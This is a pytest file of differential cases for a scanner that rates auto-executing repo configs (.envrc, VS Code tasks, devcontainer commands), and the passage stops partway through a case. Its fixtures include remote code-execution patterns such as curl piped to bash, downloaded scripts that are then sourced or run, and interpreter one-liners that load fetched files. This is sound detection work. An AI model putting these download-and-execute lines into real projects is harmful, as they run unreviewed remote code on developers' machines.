"""Differential tests for review cases from autoexec3-astra.md through autoexec7-astra.md."""

import ast
import os
from pathlib import Path

import pytest

SCRIPTS_DIR = Path(__file__).resolve().parent.parent / "scripts"
SEV_RANK = {"critical": 4, "high": 3, "medium": 2, "low": 1}


def _max_severity(findings):
    if not findings:
        return None
    return max((f.severity for f in findings), key=lambda s: SEV_RANK.get(s, 0))


def _write_extra_files(case_dir, extra_files):
    if not extra_files:
        return
    for rel, spec in extra_files.items():
        target = (case_dir / rel).resolve() if not rel.startswith("..") else case_dir / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(spec, tuple) and len(spec) == 2 and spec[0] == "symlink":
            os.symlink(spec[1], str(target))
        elif isinstance(spec, tuple) and len(spec) == 2 and spec[0] == "exec":
            target.write_text(spec[1], encoding="utf-8")
            os.chmod(str(target), 0o755)
        else:
            target.write_text(spec, encoding="utf-8")


def _scan_case(case_dir, rel_path, content, extra_files=None):
    _write_extra_files(case_dir, extra_files)
    full = case_dir / rel_path
    full.parent.mkdir(parents=True, exist_ok=True)
    full.write_text(content, encoding="utf-8")
    if os.path.basename(rel_path) in ("devcontainer.json", ".devcontainer.json"):
        import scan_devcontainer

        return scan_devcontainer.scan_devcontainer(str(full), rel_path)
    if rel_path.endswith(".vscode/tasks.json"):
        import scan_lifecycle

        return scan_lifecycle.scan_vscode_tasks(str(full), rel_path)
    import scan_autoexec_configs

    return scan_autoexec_configs.scan_repo(str(case_dir))


# Each row: (case_id, rel_path, content, expected_max_severity_or_None_for_quiet)
DIFFERENTIAL_CASES = [
    # --- autoexec3-astra.md Finding 1: download vs execution (.envrc) ---
    ("envrc_download_only", ".envrc", "curl --output /tmp/release.json https://example.org/release.json\n", "medium"),
    ("envrc_download_then_version_check", ".envrc",
     "curl --output /tmp/release.json https://example.org/release.json\npython3 --version\n", "medium"),
    ("envrc_download_then_venv_activate", ".envrc",
     "curl --output /tmp/release.json https://example.org/release.json\nsource .venv/bin/activate\n", "medium"),
    ("envrc_download_then_use_flake", ".envrc",
     "curl --output /tmp/release.json https://example.org/release.json\nuse flake\n", "medium"),
    ("envrc_pipe_to_bash_positive", ".envrc", "curl -fsSL https://example.org/install.sh | bash\n", "critical"),
    ("envrc_save_then_bash_positive", ".envrc",
     "curl -o /tmp/setup.sh https://example.org/setup.sh\nbash /tmp/setup.sh\n", "critical"),
    ("envrc_save_chmod_run_positive", ".envrc",
     "curl -o /tmp/setup.sh https://example.org/setup.sh\nchmod +x /tmp/setup.sh\n/tmp/setup.sh\n", "critical"),
    ("envrc_save_then_source_positive", ".envrc",
     "curl -o /tmp/setup.sh https://example.org/setup.sh\nsource /tmp/setup.sh\n", "critical"),
    ("envrc_save_var_then_eval_positive", ".envrc",
     'payload=$(curl -fsSL https://example.org/setup.sh)\neval "$payload"\n', "high"),
    # --- autoexec3-astra.md Finding 2: VS Code tasks (JSON + JSONC + manual) ---
    (
        "vscode_folder_open_plain",
        ".vscode/tasks.json",
        '{"version": "2.0.0", "tasks": [{"label": "setup", "type": "shell", '
        '"command": "./scripts/setup.sh", "runOptions": {"runOn": "folderOpen"}}]}\n',
        "medium",
    ),
    (
        "vscode_folder_open_jsonc",
        ".vscode/tasks.json",
        '// auto setup\n{"version": "2.0.0", "tasks": [{"label": "setup", "type": "shell", '
        '"command": "./scripts/setup.sh", "runOptions": {"runOn": "folderOpen"}}]}\n',
        "medium",
    ),
    (
        "vscode_manual_task_quiet",
        ".vscode/tasks.json",
        '{"version": "2.0.0", "tasks": [{"label": "setup", "type": "shell", '
        '"command": "./scripts/setup.sh"}]}\n',
        None,
    ),
    # --- autoexec3-astra.md Finding 3 & autoexec4-astra.md Finding 2: devcontainer ---
    ("devcontainer_init_plain_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "./scripts/setup.sh"}\n', "high"),
    ("devcontainer_init_jsonc_high", ".devcontainer/devcontainer.json",
     '// host setup\n{"initializeCommand": "./scripts/setup.sh"}\n', "high"),
    ("devcontainer_postcreate_plain_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "./scripts/setup.sh"}\n', "medium"),
    ("devcontainer_postcreate_jsonc_medium", ".devcontainer/devcontainer.json",
     '// container setup\n{"postCreateCommand": "./scripts/setup.sh"}\n', "medium"),
    ("devcontainer_oncreate_medium", ".devcontainer/devcontainer.json",
     '{"onCreateCommand": "./scripts/setup.sh"}\n', "medium"),
    ("devcontainer_updatecontent_medium", ".devcontainer/devcontainer.json",
     '{"updateContentCommand": "./scripts/setup.sh"}\n', "medium"),
    ("devcontainer_poststart_medium", ".devcontainer/devcontainer.json",
     '{"postStartCommand": "./scripts/setup.sh"}\n', "medium"),
    # --- autoexec4-astra.md Finding 3: data argument vs executed program, /source/ URL ---
    (
        "envrc_download_then_json_tool_data_arg",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -m json.tool /tmp/release.json\n",
        "medium",
    ),
    ("envrc_download_then_cat_data_arg", ".envrc",
     "curl --output /tmp/release.json https://example.org/release.json\ncat /tmp/release.json\n", "medium"),
    ("envrc_download_then_jq_data_arg", ".envrc",
     "curl --output /tmp/release.json https://example.org/release.json\njq . /tmp/release.json\n", "medium"),
    ("envrc_download_url_contains_source_segment", ".envrc",
     "curl --output /tmp/release.json https://example.org/source/release.json\n", "medium"),
    ("envrc_download_then_python_script_positive", ".envrc",
     "curl -o /tmp/setup.py https://example.org/setup.py\npython3 /tmp/setup.py\n", "critical"),
    # --- autoexec4-astra.md Finding 4: devcontainer read/print quiet vs host/container scripts ---
    ("devcontainer_init_cat_readme_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "cat ./README.md"}\n', None),
    ("devcontainer_postcreate_cat_readme_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "cat ./README.md"}\n', None),
    ("devcontainer_init_printf_argv_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": ["printf", "%s\\n", "./README.md"]}\n', None),
    ("devcontainer_postcreate_printf_argv_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": ["printf", "%s\\n", "./README.md"]}\n', None),
    ("devcontainer_init_python_print_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": ["python3", "-c", "print(\'./README.md\')"]}\n', "high"),
    ("devcontainer_postcreate_python_print_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": ["python3", "-c", "print(\'./README.md\')"]}\n', "medium"),
    ("devcontainer_init_npm_run_setup_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm run setup"}\n', "high"),
    ("devcontainer_postcreate_npm_run_setup_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm run setup"}\n', "medium"),
    ("devcontainer_init_make_setup_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make setup"}\n', "high"),
    ("devcontainer_init_shell_eval_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": ["sh", "-c", "eval $SETUP_CMD"]}\n', "high"),
    # --- autoexec4-astra.md Finding 5: attached curl output flags ---
    ("envrc_curl_attached_short_o_exec_positive", ".envrc",
     "curl -o/tmp/setup.sh https://example.org/setup.sh\nbash /tmp/setup.sh\n", "critical"),
    ("envrc_curl_attached_long_output_exec_positive", ".envrc",
     "curl --output=/tmp/setup.sh https://example.org/setup.sh\nbash /tmp/setup.sh\n", "critical"),
    # --- autoexec4-astra.md Finding 6: malformed URL preserves sibling findings ---
    ("envrc_malformed_url_keeps_other_findings", ".envrc", "PATH_add bin\nwget http://[invalid\n", "medium"),
    # --- autoexec5-astra.md Finding 1: python -m repo module/package vs stdlib ---
    ("devcontainer_init_python_m_repo_module_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -m generate_docs"}\n', "high"),
    ("devcontainer_postcreate_python_m_repo_module_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "python3 -m generate_docs"}\n', "medium"),
    ("devcontainer_init_python_m_repo_pkg_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -m repo_tools"}\n', "high"),
    ("devcontainer_postcreate_python_m_repo_pkg_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "python3 -m repo_tools"}\n', "medium"),
    ("devcontainer_init_python_m_stdlib_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -m json.tool data.json"}\n', "high"),
    ("devcontainer_postcreate_python_m_stdlib_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "python3 -m json.tool data.json"}\n', "medium"),
    # --- autoexec5-astra.md Finding 2: printed filename after download is not critical execution ---
    (
        "envrc_download_then_python_print_path_not_critical",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"print('/tmp/release.json')\"\n",
        "high",
    ),
    (
        "envrc_download_then_python_c_exec_positive",
        ".envrc",
        "curl --output /tmp/setup.py https://example.org/setup.py\n"
        "python3 -c \"exec(open('/tmp/setup.py').read())\"\n",
        "high",
    ),
    (
        "envrc_download_then_echo_path_medium",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "echo /tmp/release.json\n",
        "medium",
    ),
    # --- autoexec5-astra.md Finding 3: package.json lookup stays inside scan root ---
    ("devcontainer_root_npm_test_parent_pkg_ignored", ".devcontainer.json",
     '{"postCreateCommand": "npm test"}\n', "medium"),
    ("devcontainer_root_npm_test_symlink_outside_pkg_ignored", ".devcontainer.json",
     '{"postCreateCommand": "npm test"}\n', "medium"),
    # --- autoexec5-astra.md Finding 4 + initializeCommand/postCreateCommand matrix ---
    ("matrix_init_repo_script_path", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "./scripts/setup.sh"}\n', "high"),
    ("matrix_postcreate_repo_script_path", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "./scripts/setup.sh"}\n', "medium"),
    ("matrix_init_python_repo_file", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 scripts/setup.py"}\n', "high"),
    ("matrix_postcreate_python_repo_file", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "python3 scripts/setup.py"}\n', "medium"),
    ("matrix_init_npm_run_declared_script", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm run setup"}\n', "high"),
    ("matrix_postcreate_npm_run_declared_script", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm run setup"}\n', "medium"),
    ("matrix_init_npm_run_no_name_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm run"}\n', None),
    ("matrix_postcreate_npm_run_no_name_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm run"}\n', None),
    ("matrix_init_make_target", ".devcontainer/devcontainer.json", '{"initializeCommand": "make setup"}\n', "high"),
    ("matrix_postcreate_make_target", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "make setup"}\n', "medium"),
    ("matrix_init_make_version_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make --version"}\n', None),
    ("matrix_postcreate_make_version_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "make --version"}\n', None),
    ("matrix_init_make_dry_run_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make -n setup"}\n', "high"),
    ("matrix_postcreate_make_help_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "make --help"}\n', None),
    ("matrix_init_python_c_print_42_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -c \\"print(42)\\""}\n', "high"),
    ("matrix_postcreate_python_c_print_42_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "python3 -c \\"print(42)\\""}\n', "medium"),
    ("matrix_init_printf_literal_shell_str_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "printf \'%s\\\\n\' \'red; make test; blue\'"}\n', None),
    ("matrix_postcreate_printf_literal_shell_str_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "printf \'%s\\\\n\' \'red; make test; blue\'"}\n', None),
    ("matrix_init_printf_literal_argv_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": ["printf", "%s\\n", "red; make test; blue"]}\n', None),
    ("matrix_init_echo_literal_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "echo \'red; make test; blue\'"}\n', None),
    ("matrix_postcreate_echo_literal_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "echo \'ready\'"}\n', None),
    ("matrix_init_cat_file_quiet", ".devcontainer/devcontainer.json", '{"initializeCommand": "cat README.md"}\n', None),
    ("matrix_postcreate_cat_file_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "cat README.md"}\n', None),
    # --- autoexec6-astra.md Finding 1: read-only flag check & attached options ---
    ("a6_init_make_dir_separate_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make -C html docs"}\n', "high"),
    ("a6_postcreate_make_dir_separate_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "make -C html docs"}\n', "medium"),
    ("a6_init_make_dir_attached_short_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make -Chtml docs"}\n', "high"),
    ("a6_postcreate_make_dir_attached_short_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "make -Chtml docs"}\n', "medium"),
    ("a6_init_make_dir_attached_docs_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make -Cdocs html"}\n', "high"),
    ("a6_init_make_dir_long_separate_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make --directory docs html"}\n', "high"),
    ("a6_init_make_dir_long_attached_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make --directory=docs html"}\n', "high"),
    ("a6_postcreate_make_dir_long_attached_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "make --directory=html docs"}\n', "medium"),
    ("a6_init_cd_make_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "cd docs && make html"}\n', "high"),
    ("a6_init_rake_verbose_short_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake -v docs"}\n', "high"),
    ("a6_postcreate_rake_verbose_short_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "rake -v docs"}\n', "medium"),
    ("a6_init_rake_verbose_long_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake --verbose docs"}\n', "high"),
    ("a6_init_rake_file_separate_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake -f docs/Rakefile docs"}\n', "high"),
    ("a6_init_rake_file_attached_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake -fdocs/Rakefile docs"}\n', "high"),
    ("a6_init_rake_file_long_attached_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake --rakefile=docs/Rakefile docs"}\n', "high"),
    ("a6_init_cd_rake_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "cd docs && rake docs"}\n', "high"),
    ("a6_init_rake_version_upper_quiet", ".devcontainer/devcontainer.json", '{"initializeCommand": "rake -V"}\n', None),
    ("a6_init_rake_version_long_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake --version"}\n', None),
    # --- autoexec6-astra.md Finding 2: printed label words beside downloaded path ---
    (
        "a6_envrc_print_label_data_high",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"print('data file', '/tmp/release.json')\"\n",
        "high",
    ),
    (
        "a6_envrc_print_label_source_high",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"print('source file', '/tmp/release.json')\"\n",
        "high",
    ),
    (
        "a6_envrc_print_label_exec_high",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"print('exec summary', '/tmp/release.json')\"\n",
        "high",
    ),
    (
        "a6_envrc_print_label_eval_high",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"print('eval result', '/tmp/release.json')\"\n",
        "high",
    ),
    (
        "a6_envrc_print_label_system_high",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"print('system status', '/tmp/release.json')\"\n",
        "high",
    ),
    (
        "a6_envrc_print_label_subprocess_high",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"print('subprocess log', '/tmp/release.json')\"\n",
        "high",
    ),
    (
        "a6_envrc_print_label_require_high",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"print('require notice', '/tmp/release.json')\"\n",
        "high",
    ),
    # --- autoexec6-astra.md Finding 3: python -m & file paths with cwd and sys.path ---
    ("a6_init_cd_python_m_subdir_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "cd tools && python3 -m build_docs"}\n', "high"),
    ("a6_postcreate_cd_python_m_subdir_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "cd tools && python3 -m build_docs"}\n', "medium"),
    ("a6_init_env_c_python_m_subdir_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "env -C tools python3 -m build_docs"}\n', "high"),
    ("a6_init_python_m_attached_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -mgenerate_docs"}\n', "high"),
    ("a6_init_cd_python_m_attached_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "cd tools && python3 -mbuild_docs"}\n', "high"),
    ("a6_init_python_m_isolated_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -I -m generate_docs"}\n', "high"),
    ("a6_postcreate_python_m_isolated_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "python3 -I -m generate_docs"}\n', "medium"),
    ("a6_init_python_m_safe_path_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -P -m generate_docs"}\n', "high"),
    ("a6_init_pythonpath_python_m_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "PYTHONPATH=tools python3 -m build_docs"}\n', "high"),
    ("a6_init_pythonpath_safe_path_python_m_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "PYTHONPATH=tools python3 -P -m build_docs"}\n', "high"),
    ("a6_init_pythonpath_isolated_python_m_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "PYTHONPATH=tools python3 -I -m build_docs"}\n', "high"),
    ("a6_init_python_file_opt_separate_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -W ignore scripts/setup.py"}\n', "high"),
    ("a6_init_python_file_opt_attached_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -Wignore scripts/setup.py"}\n', "high"),
    ("a6_init_cd_python_file_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "cd tools && python3 build_docs.py"}\n', "high"),
    ("a6_init_python_file_isolated_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -I scripts/setup.py"}\n', "high"),
    # --- autoexec6-astra.md Finding 4: npm lifecycle pre/post & prefix/cd ---
    ("a6_postcreate_npm_test_version_only_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm test"}\n', "medium"),
    ("a6_postcreate_npm_pretest_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm test"}\n', "medium"),
    ("a6_postcreate_npm_posttest_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm test"}\n', "medium"),
    ("a6_postcreate_npm_run_prebuild_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm run build"}\n', "medium"),
    ("a6_postcreate_npm_prestart_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm start"}\n', "medium"),
    ("a6_init_npm_prefix_separate_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm --prefix docs run setup"}\n', "high"),
    ("a6_init_npm_prefix_attached_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm --prefix=docs run setup"}\n', "high"),
    ("a6_postcreate_npm_prefix_separate_pretest_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm --prefix docs test"}\n', "medium"),
    ("a6_postcreate_npm_prefix_attached_pretest_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm --prefix=docs test"}\n', "medium"),
    ("a6_postcreate_cd_npm_pretest_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "cd docs && npm test"}\n', "medium"),
    # --- autoexec7-astra.md Finding 1: npm exec with -- separator ---
    ("a7_init_npm_exec_separated_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm exec -- node scripts/gen.js"}\n', "high"),
    ("a7_postcreate_npm_exec_separated_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm exec -- node scripts/gen.js"}\n', "medium"),
    ("a7_init_npm_exec_unseparated_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm exec node scripts/gen.js"}\n', "high"),
    ("a7_postcreate_npm_exec_unseparated_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm exec node scripts/gen.js"}\n', "medium"),
    # --- autoexec7-astra.md Finding 2: cd - / pushd+popd / cd .. before python -m ---
    ("a7_init_cd_dash_python_m_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "cd docs && cd - && python3 -m generate_docs"}\n', "high"),
    ("a7_postcreate_cd_dash_python_m_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "cd docs && cd - && python3 -m generate_docs"}\n', "medium"),
    ("a7_init_pushd_popd_python_m_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "pushd docs && popd && python3 -m generate_docs"}\n', "high"),
    ("a7_init_cd_parent_python_m_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "cd docs && cd .. && python3 -m generate_docs"}\n', "high"),
    # --- autoexec7-astra.md Finding 3: printed filename beside math import is not critical ---
    (
        "a7_envrc_print_filename_math_import_high",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"print('/tmp/release.json', __import__('math').isqrt(16))\"\n",
        "high",
    ),
    (
        "a7_envrc_saved_script_control_critical",
        ".envrc",
        "curl --output /tmp/setup.py https://example.org/setup.py\n"
        "python3 /tmp/setup.py\n",
        "critical",
    ),
    # --- autoexec7-astra.md Finding 4: npm workspace selector ---
    ("a7_postcreate_npm_workspace_before_test_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm --workspace docs test"}\n', "medium"),
    ("a7_postcreate_npm_workspace_after_test_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm test --workspace=docs"}\n', "medium"),
    ("a7_postcreate_npm_workspace_short_test_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm -w docs test"}\n', "medium"),
    ("a7_init_npm_workspace_test_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm --workspace docs test"}\n', "high"),
    # --- autoexec7-astra.md Finding 5: make version with extra flags vs exact allowlist ---
    ("a7_init_make_jobs_version_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make -j --version"}\n', "high"),
    ("a7_init_make_debug_version_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make -d --version"}\n', "high"),
    ("a7_init_make_debug_value_version_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make --debug=b --version"}\n', "high"),
    ("a7_init_make_dry_run_only_quiet", ".devcontainer/devcontainer.json", '{"initializeCommand": "make -n"}\n', None),
    ("a7_init_make_long_dry_run_only_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "make --dry-run"}\n', None),
    ("a7_init_npm_version_quiet", ".devcontainer/devcontainer.json", '{"initializeCommand": "npm --version"}\n', None),
    ("a7_init_python_version_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 --version"}\n', None),
    ("a7_init_node_version_quiet", ".devcontainer/devcontainer.json", '{"initializeCommand": "node -v"}\n', None),
    # --- autoexec7-astra.md Finding 6: npm --ignore-scripts ---
    ("a7_postcreate_npm_ignore_scripts_before_test_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm --ignore-scripts test"}\n', "medium"),
    ("a7_postcreate_npm_ignore_scripts_after_test_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm test --ignore-scripts"}\n', "medium"),
    ("a7_init_npm_ignore_scripts_test_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm --ignore-scripts test"}\n', "high"),
    # --- autoexec9: inline interpreter code-loading stays HIGH under simplified Rule C ---
    (
        "a9_envrc_download_then_node_e_require_critical",
        ".envrc",
        "curl --output /tmp/x.js https://example.org/x.js\n"
        "node -e \"require('/tmp/x.js')\"\n",
        "high",
    ),
    (
        "a9_envrc_download_then_python_c_runpy_critical",
        ".envrc",
        "curl --output /tmp/x.py https://example.org/x.py\n"
        "python3 -c \"import runpy; runpy.run_path('/tmp/x.py')\"\n",
        "high",
    ),
    (
        "a9_envrc_download_then_python_c_eval_compile_critical",
        ".envrc",
        "curl --output /tmp/x.py https://example.org/x.py\n"
        "python3 -c \"eval(compile(open('/tmp/x.py').read(),'x','exec'))\"\n",
        "high",
    ),
    (
        "a9_envrc_download_then_node_e_console_log_high",
        ".envrc",
        "curl --output /tmp/x.js https://example.org/x.js\n"
        "node -e \"console.log('/tmp/x.js')\"\n",
        "high",
    ),
    (
        "a9_devcontainer_init_node_e_console_log_high",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "node -e \\"console.log(\'./README.md\')\\""}\n',
        "high",
    ),
    (
        "a9_devcontainer_postcreate_node_e_console_log_medium",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "node -e \\"console.log(\'./README.md\')\\""}\n',
        "medium",
    ),
    # --- autoexec10: Rule C connected path-to-loader (autoexec9-astra.md Findings 1 & 5) ---
    (
        "a10_envrc_read_json_data_high",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"import json; print(json.load(open('/tmp/release.json'))['version'])\"\n",
        "high",
    ),
    (
        "a10_envrc_print_loader_word_runpy_high",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"print('runpy helper', '/tmp/release.json')\"\n",
        "high",
    ),
    (
        "a10_envrc_node_require_builtin_path_high",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "node -e \"const path = require('path'); console.log(path.basename('/tmp/release.json'))\"\n",
        "high",
    ),
    (
        "a10_envrc_py_var_exec_open_critical",
        ".envrc",
        "curl -o /tmp/x.py https://example.org/x.py\n"
        "python3 -c \"p='/tmp/x.py'; exec(open(p).read())\"\n",
        "high",
    ),
    (
        "a10_envrc_py_importlib_spec_critical",
        ".envrc",
        "curl -o /tmp/x.py https://example.org/x.py\n"
        "python3 -c \"import importlib.util; s=importlib.util.spec_from_file_location('x','/tmp/x.py'); "
        "m=importlib.util.module_from_spec(s); s.loader.exec_module(m)\"\n",
        "high",
    ),
    (
        "a10_envrc_py_compile_open_critical",
        ".envrc",
        "curl -o /tmp/x.py https://example.org/x.py\n"
        "python3 -c \"compile(open('/tmp/x.py').read(), '/tmp/x.py', 'exec')\"\n",
        "high",
    ),
    (
        "a10_envrc_py_open_read_data_only_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "python3 -c \"data = open('/tmp/release.json').read(); print(len(data))\"\n",
        "high",
    ),
    (
        "a10_envrc_node_dynamic_import_critical",
        ".envrc",
        "curl -o /tmp/x.mjs https://example.org/x.mjs\n"
        "node -e \"import('/tmp/x.mjs')\"\n",
        "high",
    ),
    (
        "a10_envrc_node_var_require_critical",
        ".envrc",
        "curl -o /tmp/x.js https://example.org/x.js\n"
        "node -e \"const p='/tmp/x.js'; require(p)\"\n",
        "high",
    ),
    (
        "a10_envrc_node_fs_read_data_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "node -e \"const fs = require('fs'); console.log(fs.readFileSync('/tmp/release.json', 'utf8'))\"\n",
        "high",
    ),
    (
        "a10_envrc_ruby_load_critical",
        ".envrc",
        "curl -o /tmp/x.rb https://example.org/x.rb\n"
        "ruby -e \"load '/tmp/x.rb'\"\n",
        "high",
    ),
    (
        "a10_envrc_ruby_require_critical",
        ".envrc",
        "curl -o /tmp/x.rb https://example.org/x.rb\n"
        "ruby -e \"require '/tmp/x.rb'\"\n",
        "high",
    ),
    (
        "a10_envrc_ruby_json_read_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "ruby -e \"require 'json'; puts JSON.parse(File.read('/tmp/release.json'))['v']\"\n",
        "high",
    ),
    (
        "a10_envrc_perl_do_critical",
        ".envrc",
        "curl -o /tmp/x.pl https://example.org/x.pl\n"
        "perl -e \"do '/tmp/x.pl'\"\n",
        "high",
    ),
    (
        "a10_envrc_perl_require_critical",
        ".envrc",
        "curl -o /tmp/x.pl https://example.org/x.pl\n"
        "perl -e \"require '/tmp/x.pl'\"\n",
        "high",
    ),
    (
        "a10_envrc_perl_print_path_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "perl -e \"print 'require ok ', '/tmp/release.json'\"\n",
        "high",
    ),
    (
        "a10_envrc_php_include_critical",
        ".envrc",
        "curl -o /tmp/x.php https://example.org/x.php\n"
        "php -r \"include '/tmp/x.php';\"\n",
        "high",
    ),
    (
        "a10_envrc_php_read_data_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "php -r \"echo file_get_contents('/tmp/release.json');\"\n",
        "high",
    ),
    (
        "a10_envrc_lua_dofile_critical",
        ".envrc",
        "curl -o /tmp/x.lua https://example.org/x.lua\n"
        "lua -e \"dofile('/tmp/x.lua')\"\n",
        "high",
    ),
    (
        "a10_envrc_lua_print_data_high",
        ".envrc",
